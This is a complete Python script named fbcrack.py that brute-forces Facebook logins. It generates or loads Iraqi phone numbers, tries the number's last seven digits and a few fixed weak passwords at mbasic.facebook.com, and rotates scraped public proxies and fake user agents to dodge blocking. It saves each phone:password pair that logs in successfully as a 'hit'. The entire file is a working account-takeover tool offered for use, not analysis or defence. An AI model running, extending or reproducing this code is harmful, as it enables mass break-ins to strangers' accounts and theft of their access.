#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
fbcrack.py — Facebook Iraqi checker (async CLI)

    pip install curl_cffi httpx
    python fbcrack.py
"""

import asyncio
import csv
import os
import random
import re
import secrets
import sys
import time
import uuid
from collections import deque
from datetime import datetime
from html import unescape
from pathlib import Path
from urllib.parse import urljoin

try:
    from curl_cffi.requests import AsyncSession
    HAS_CURL = True
except ImportError:
    AsyncSession = None
    HAS_CURL = False

import httpx

if os.name == "nt":
    os.system("")


class C:
    R = "\033[0m"; B = "\033[1m"; D = "\033[2m"
    CY = "\033[96m"; MG = "\033[95m"; GR = "\033[92m"
    RD = "\033[91m"; YL = "\033[93m"; BL = "\033[94m"; WH = "\033[97m"


def clr(t, c):
    return f"{c}{t}{C.R}"


BASE = "https://mbasic.facebook.com"
LOGIN = f"{BASE}/login.php?locale=en_US"

STATIC_PASSWORDS = ["1122334455", "1234512345", "1234554321"]
PREFIXES = ["750", "751", "770", "771", "780", "781"]

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 11; SM-A525F) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/121.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 10; MAR-LX1A) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/119.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; CPH2207) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/122.0.0.0 Mobile Safari/537.36",
]

PROXY_SOURCES = [
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=5000&country=all&ssl=all&anonymity=all",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://proxy-list.download/api/v1/get?type=http",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt",
    "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/http.txt",
    "https://raw.githubusercontent.com/zloi-user/hideip.me/main/http.txt",
]

FAIL_LIMIT = 2
VALIDATE_TIMEOUT = 10.0
VALIDATE_CONC = 250
VALIDATE_URL = "https://mbasic.facebook.com/robots.txt"
KEEP_ON_WIPE = 300


# ─────────────────────── http wrapper ───────────────────────
class Session:
    def __init__(self, proxy=None):
        self.proxy = proxy
        self._s = None

    async def __aenter__(self):
        url = f"http://{self.proxy}" if self.proxy else None
        if HAS_CURL:
            self._s = AsyncSession(impersonate="chrome", timeout=30)
            if url:
                self._s.proxies = {"http": url, "https": url}
        else:
            kw = dict(
                timeout=httpx.Timeout(30.0),
                verify=False,
                follow_redirects=True,
                limits=httpx.Limits(max_connections=4, max_keepalive_connections=2),
            )
            try:
                self._s = httpx.AsyncClient(proxy=url, **kw)
            except TypeError:
                self._s = httpx.AsyncClient(proxies=url, **kw)
        return self

    async def __aexit__(self, *a):
        try:
            if HAS_CURL:
                await self._s.close()
            else:
                await self._s.aclose()
        except Exception:
            pass

    async def _do(self, method, url, **kw):
        r = await getattr(self._s, method)(url, **kw)
        return r.status_code, r.text, str(r.url)

    async def get(self, url, timeout=None, headers=None):
        kw = {}
        if timeout:
            kw["timeout"] = timeout
        if headers:
            kw["headers"] = headers
        return await self._do("get", url, **kw)

    async def post(self, url, data=None, headers=None, timeout=None):
        kw = {"data": data}
        if headers:
            kw["headers"] = headers
        if timeout:
            kw["timeout"] = timeout
        return await self._do("post", url, **kw)

    def cookie(self, name):
        try:
            return self._s.cookies.get(name)
        except Exception:
            return None

    def cookies(self):
        try:
            return dict(self._s.cookies)
        except Exception:
            return {}


# ─────────────────────── proxy pool ───────────────────────
class ProxyPool:
    def __init__(self):
        self.alive = []
        self.dead = set()
        self.fails = {}
        self.busy = set()
        self.i = 0
        self.enabled = True
        self.validated = False
        self.val_ok = 0
        self.val_bad = 0
        self.val_total = 0

    def load_file(self, path="proxies.txt"):
        p = Path(path)
        if not p.exists():
            return 0
        got = [l.strip() for l in p.read_text().splitlines()
               if re.fullmatch(r"\d{1,3}(?:\.\d{1,3}){3}:\d{2,5}", l.strip())]
        self.alive = list(dict.fromkeys(self.alive + got))
        return len(got)

    async def fetch(self):
        found = set()

        async def one(url):
            try:
                async with Session() as s:
                    st, txt, _ = await s.get(url, timeout=20)
                    if st == 200:
                        for line in txt.splitlines():
                            t = line.strip()
                            if re.fullmatch(r"\d{1,3}(?:\.\d{1,3}){3}:\d{2,5}", t):
                                found.add(t)
            except Exception:
                pass

        await asyncio.gather(*(one(u) for u in PROXY_SOURCES))
        self.alive = list(dict.fromkeys(self.alive + sorted(found)))
        self.validated = False
        return len(self.alive)

    async def validate(self, on_tick=None):
        pool = [p for p in self.alive if p not in self.dead]
        self.val_total = len(pool)
        self.val_ok = 0
        self.val_bad = 0
        if not pool:
            return 0
        sem = asyncio.Semaphore(VALIDATE_CONC)
        lock = asyncio.Lock()

        async def probe(px):
            try:
                async with Session(px) as s:
                    st, _, _ = await s.get(VALIDATE_URL, timeout=VALIDATE_TIMEOUT,
                                           headers={"User-Agent": random.choice(USER_AGENTS)})
                    return st < 500
            except Exception:
                return False

        async def chk(px):
            async with sem:
                ok = await probe(px)
                if not ok:
                    ok = await probe(px)          # one retry before dropping
                async with lock:
                    if ok:
                        self.val_ok += 1
                    else:
                        self.val_bad += 1
                        self.dead.add(px)
                    if on_tick:
                        on_tick()

        await asyncio.gather(*(chk(p) for p in pool))
        self.alive = [p for p in self.alive if p not in self.dead]
        self.dead.clear()
        self.fails.clear()
        self.validated = True
        return len(self.alive)

    def acquire(self):
        if not self.enabled or not self.alive:
            return None
        n = len(self.alive)
        for _ in range(n):
            p = self.alive[self.i % n]
            self.i += 1
            if p in self.dead or p in self.busy:
                continue
            self.busy.add(p)
            return p
        return None

    def release(self, p, ok):
        if not p:
            return
        self.busy.discard(p)
        if ok:
            self.fails[p] = 0
        else:
            self.fails[p] = self.fails.get(p, 0) + 1
            if self.fails[p] >= FAIL_LIMIT:
                self.dead.add(p)

    def count(self):
        return max(0, len(self.alive) - len(self.dead))


# ─────────────────────── state ───────────────────────
CFG = {"count": 200, "conc": 30, "delay": 8, "jitter": 8,
       "attempts": 4, "retries": 2, "prefixes": PREFIXES}

POOL = ProxyPool()
OUT = Path("fb_results.csv")
CSV_LOCK = asyncio.Lock()


class UI:
    def __init__(self):
        self.inflight = {}
        self.recent = deque(maxlen=16)
        self.checked = 0
        self.hits = []
        self.netfail = 0
        self.t0 = time.time()
        self.mode = "idle"
        self._task = None

    def rate(self):
        return self.checked / max(time.time() - self.t0, 0.001)

    def frame(self):
        lines = []
        lines.append(clr("  FACEBOOK IRAQI CHECKER", C.BL) + clr(f"   [{self.mode}]", C.D))
        lines.append(clr("  " + "-" * 68, C.D))
        lines.append(
            f"  checked {clr(self.checked, C.WH)} | hits {clr(len(self.hits), C.GR)} | "
            f"fail {clr(self.checked - len(self.hits) - self.netfail, C.D)} | "
            f"net {clr(self.netfail, C.RD)} | {self.rate():.1f}/s")
        lines.append(
            f"  proxies {clr(POOL.count(), C.WH)} alive | {clr(len(POOL.dead), C.RD)} dead | "
            f"{len(POOL.busy)} busy")

        if POOL.val_total and self.mode == "validating":
            pct = int((POOL.val_ok + POOL.val_bad) / max(POOL.val_total, 1) * 100)
            bar = "#" * (pct // 3) + "-" * (33 - pct // 3)
            lines.append(f"  [{bar}] {pct}%  ok {POOL.val_ok} bad {POOL.val_bad}")
        lines.append("")

        lines.append(clr("  IN FLIGHT", C.CY))
        items = list(self.inflight.items())[:14]
        if not items:
            lines.append(clr("   -", C.D))
        for phone, state in items:
            lines.append(f"   {phone}  {state}")
        lines.append("")

        lines.append(clr("  RECENT", C.CY))
        if not self.recent:
            lines.append(clr("   -", C.D))
        for phone, pw, status, tag in self.recent:
            lines.append(f"   {clr(status.ljust(9), tag)} {phone}  {pw}")

        out = "\033[H"
        for ln in lines:
            out += ln + "\033[K\n"
        out += "\033[J"
        sys.stdout.write(out)
        sys.stdout.flush()

    async def loop(self):
        while True:
            self.frame()
            await asyncio.sleep(0.12)

    def start(self):
        sys.stdout.write("\033[?25l")
        self.frame()

    def stop(self):
        sys.stdout.write("\033[?25h")
        sys.stdout.flush()

    async def run_with(self, coro):
        task = asyncio.create_task(self.loop())
        try:
            await coro
        finally:
            task.cancel()
            try:
                await task
            except asyncio.CancelledError:
                pass
            self.stop()


# ─────────────────────── login ───────────────────────
def parse_hidden(html):
    data = {}
    for m in re.finditer(r"<input[^>]*>", html):
        tag = m.group(0)
        if 'type="hidden"' not in tag:
            continue
        n = re.search(r'name="([^"]*)"', tag)
        v = re.search(r'value="([^"]*)"', tag)
        if n:
            data[unescape(n.group(1))] = unescape(v.group(1)) if v else ""
    return data


async def attempt(phone, pw, n, proxy):
    ua = random.choice(USER_AGENTS)
    try:
        async with Session(proxy) as s:
            st, html, _ = await s.get(LOGIN, timeout=20, headers={"User-Agent": ua})
            if st != 200 or "<form" not in html:
                return "NETERR", f"bootstrap {st}"

            action = "/login/device-based/regular/login/?login_attempt=1&lwv=100"
            m = re.search(r'<form[^>]+action="([^"]+)"', html)
            if m:
                action = unescape(m.group(1))
            url = urljoin(BASE, action)

            data = parse_hidden(html)
            data.update({"email": phone, "pass": pw, "login": "Log In",
                         "unrecognized_tries": str(n)})

            await asyncio.sleep(random.uniform(0.5, 1.8))
            st, body, final = await s.post(url, data=data, timeout=30,
                                           headers={"User-Agent": ua, "Referer": LOGIN})

            if s.cookie("c_user"):
                return "HIT", s.cookie("c_user") or ""

            low = (body or "").lower()
            fl = final.lower()

            if "checkpoint" in fl or "checkpoint" in low:
                return "CHECKPOINT", final
            if "two_step" in fl or "two-factor" in low or "two_step_verification" in low:
                return "2FA", ""
            if ("incorrect" in low or "wrong password" in low
                    or "login/device-based/validate-password" in fl):
                return "FAIL", ""
            if ("find an account" in low or "no account" in low
                    or "isn't connected to an account" in low):
                return "NOTFOUND", ""
            if st == 429 or "too many" in low or "try again later" in low:
                return "BLOCKED", ""
            if "cookies" in low and "continue" in low:
                return "HIT", ""
            return "ERROR", f"{st} {fl[-40:]}"
    except Exception as e:
        return "NETERR", type(e).__name__


TAGS = {"HIT": C.GR, "2FA": C.CY, "CHECKPOINT": C.YL, "FAIL": C.D,
        "NOTFOUND": C.D, "WAIT": C.BL, "BLOCKED": C.RD,
        "ERROR": C.RD, "NETERR": C.RD}


async def write_row(row):
    async with CSV_LOCK:
        new = not OUT.exists()
        with OUT.open("a", newline="", encoding="utf-8") as f:
            w = csv.writer(f)
            if new:
                w.writerow(["phone", "password", "status", "extra", "time"])
            w.writerow(row + [datetime.now().isoformat(timespec="seconds")])


async def handle(ui, phone, pws):
    for n, pw in enumerate(pws, 1):
        ui.inflight[phone] = f"{clr('TRY', C.CY)} {pw}"
        status, extra = "NETERR", ""
        for _ in range(CFG["retries"] + 1):
            proxy = POOL.acquire()
            status, extra = await attempt(phone, pw, n, proxy)
            POOL.release(proxy, status != "NETERR")
            if status != "NETERR":
                break

        ui.checked += 1
        if status == "NETERR":
            ui.netfail += 1
        ui.recent.appendleft((phone, pw, status, TAGS[status]))
        await write_row([phone, pw, status, extra])

        if status == "HIT":
            ui.hits.append((phone, pw, extra))
            with Path("fb_hits.txt").open("a") as f:
                f.write(f"{phone}:{pw} -> uid {extra}\n")
            break
        if status in ("2FA", "CHECKPOINT", "BLOCKED", "NOTFOUND"):
            break
        if status == "WAIT":
            ui.inflight[phone] = f"{clr('WAIT', C.BL)} {pw}"
            await asyncio.sleep(300)
        elif n < len(pws):
            await asyncio.sleep(CFG["delay"] + random.uniform(0, CFG["jitter"]))

    ui.inflight.pop(phone, None)


async def run(ui, numbers=None, total=None):
    q = asyncio.Queue()
    if numbers:
        for phone in numbers:
            tail = re.sub(r"\D", "", phone)[-7:]
            await q.put((phone, ([tail] + STATIC_PASSWORDS)[: CFG["attempts"]]))
        total = len(numbers)
    else:
        for _ in range(total):
            pfx = random.choice(CFG["prefixes"])
            tail = "".join(random.choices("0123456789", k=7))
            await q.put(("+964" + pfx + tail,
                         ([tail] + STATIC_PASSWORDS)[: CFG["attempts"]]))

    backup = list(POOL.alive)
    if POOL.count() and not POOL.validated:
        ui.mode = "validating"
        await POOL.validate(on_tick=ui.frame)
        if POOL.count() == 0 and backup:
            random.shuffle(backup)
            POOL.alive = backup[:KEEP_ON_WIPE]
            POOL.validated = False
            ui.mode = "running (unvalidated)"
    ui.mode = "running (direct)" if not POOL.count() else ui.mode

    ui.t0 = time.time()
    ui.checked = 0

    async def worker():
        while True:
            try:
                phone, pws = q.get_nowait()
            except asyncio.QueueEmpty:
                return
            try:
                await handle(ui, phone, pws)
            except Exception:
                ui.inflight.pop(phone, None)
            finally:
                q.task_done()

    await asyncio.gather(*(asyncio.create_task(worker()) for _ in range(CFG["conc"])))
    ui.mode = "done"
    ui.frame()


async def validate_ui(ui):
    ui.mode = "validating"
    await POOL.validate(on_tick=ui.frame)


# ─────────────────────── menus ───────────────────────
def ask(msg, default):
    v = input(clr(f"  {msg} [{default}]: ", C.CY)).strip()
    return int(v) if v.isdigit() else default


def menu_settings():
    while True:
        os.system("cls" if os.name == "nt" else "clear")
        print(clr("  -- SETTINGS --", C.YL))
        print(f"  1) accounts          : {CFG['count']}")
        print(f"  2) concurrency       : {CFG['conc']}")
        print(f"  3) delay (sec)       : {CFG['delay']}")
        print(f"  4) jitter            : {CFG['jitter']}")
        print(f"  5) attempts/account  : {CFG['attempts']}")
        print(f"  6) proxy retries     : {CFG['retries']}")
        print(f"  7) prefixes          : {','.join(CFG['prefixes'])}")
        print("  8) back")
        c = input(clr("  > ", C.MG)).strip()
        if c == "1": CFG["count"] = ask("count", CFG["count"])
        elif c == "2": CFG["conc"] = max(1, ask("concurrency", CFG["conc"]))
        elif c == "3": CFG["delay"] = ask("delay", CFG["delay"])
        elif c == "4": CFG["jitter"] = ask("jitter", CFG["jitter"])
        elif c == "5": CFG["attempts"] = min(4, max(1, ask("attempts", CFG["attempts"])))
        elif c == "6": CFG["retries"] = max(0, ask("retries", CFG["retries"]))
        elif c == "7":
            s = input(clr("  prefixes: ", C.CY)).strip()
            if s: CFG["prefixes"] = [x.strip().lstrip("0") for x in s.split(",") if x.strip()]
        elif c == "8": return


def menu_proxy():
    while True:
        os.system("cls" if os.name == "nt" else "clear")
        print(clr("  -- PROXIES --", C.YL))
        print(f"  loaded {POOL.count()} | enabled {POOL.enabled} | validated {POOL.validated}")
        print("  1) fetch public list")
        print("  2) load proxies.txt")
        print("  3) test & filter")
        print("  4) enable / disable")
        print("  5) clear")
        print("  6) back")
        c = input(clr("  > ", C.MG)).strip()
        if c == "1":
            print(clr(f"  {asyncio.run(POOL.fetch())} loaded", C.GR))
        elif c == "2":
            print(clr(f"  {POOL.load_file()} loaded", C.GR))
        elif c == "3":
            ui = UI()
            ui.start()
            asyncio.run(ui.run_with(validate_ui(ui)))
            ui.frame()
            print()
        elif c == "4":
            POOL.enabled = not POOL.enabled
        elif c == "5":
            POOL.alive = []; POOL.dead.clear(); POOL.validated = False
        elif c == "6":
            return
        time.sleep(0.8)


def menu():
    while True:
        os.system("cls" if os.name == "nt" else "clear")
        print(clr("""
 ███████╗██████╗      ██████╗██╗     ██╗
 ██╔════╝██╔══██╗    ██╔════╝██║     ██║
 █████╗  ██████╔╝    ██║     ██║     ██║
 ██╔══╝  ██╔══██╗    ██║     ██║     ██║
 ██║     ██████╔╝    ╚██████╗███████╗██║
 ╚═╝     ╚═════╝      ╚═════╝╚══════╝╚═╝""", C.BL))
        print(clr("      -- FACEBOOK IRAQI CHECKER v1.1 --", C.CY))
        print(clr(f"  proxies {POOL.count()} | conc {CFG['conc']}\n", C.D))
        print("  1) start with generated numbers")
        print("  2) load from file")
        print("  3) paste numbers")
        print("  4) settings")
        print("  5) proxies")
        print("  0) exit")
        c = input(clr("\n  > ", C.MG)).strip()

        ui = UI()
        if c in ("1", "2", "3"):
            nums = None
            total = None
            if c == "1":
                total = ask("how many accounts", CFG["count"])
                if not POOL.count():
                    POOL.load_file()
            elif c == "2":
                p = Path(input(clr("  file: ", C.CY)).strip() or "phones.txt")
                if not p.exists():
                    continue
                nums = ["+" + d for d in (re.sub(r"\D", "", l) for l in p.read_text().splitlines())
                        if d.startswith("964") and len(d) == 13]
            else:
                print(clr("  numbers, empty line to start:", C.CY))
                raw = []
                while True:
                    l = input("  ")
                    if not l.strip():
                        break
                    raw.append(l)
                nums = ["+" + d for d in (re.sub(r"\D", "", t) for l in raw for t in l.split())
                        if d.startswith("964") and len(d) == 13]
            if c == "1" or nums:
                os.system("cls" if os.name == "nt" else "clear")
                ui.start()
                try:
                    asyncio.run(ui.run_with(run(ui, numbers=nums, total=total)))
                finally:
                    ui.stop()
                print(clr(f"\n  done: {len(ui.hits)} hits\n", C.GR))
                input("  Enter...")
        elif c == "4":
            menu_settings()
        elif c == "5":
            menu_proxy()
        elif c == "0":
            return


if __name__ == "__main__":
    POOL.load_file()
    try:
        menu()
    except KeyboardInterrupt:
        sys.stdout.write("\033[?25h\n")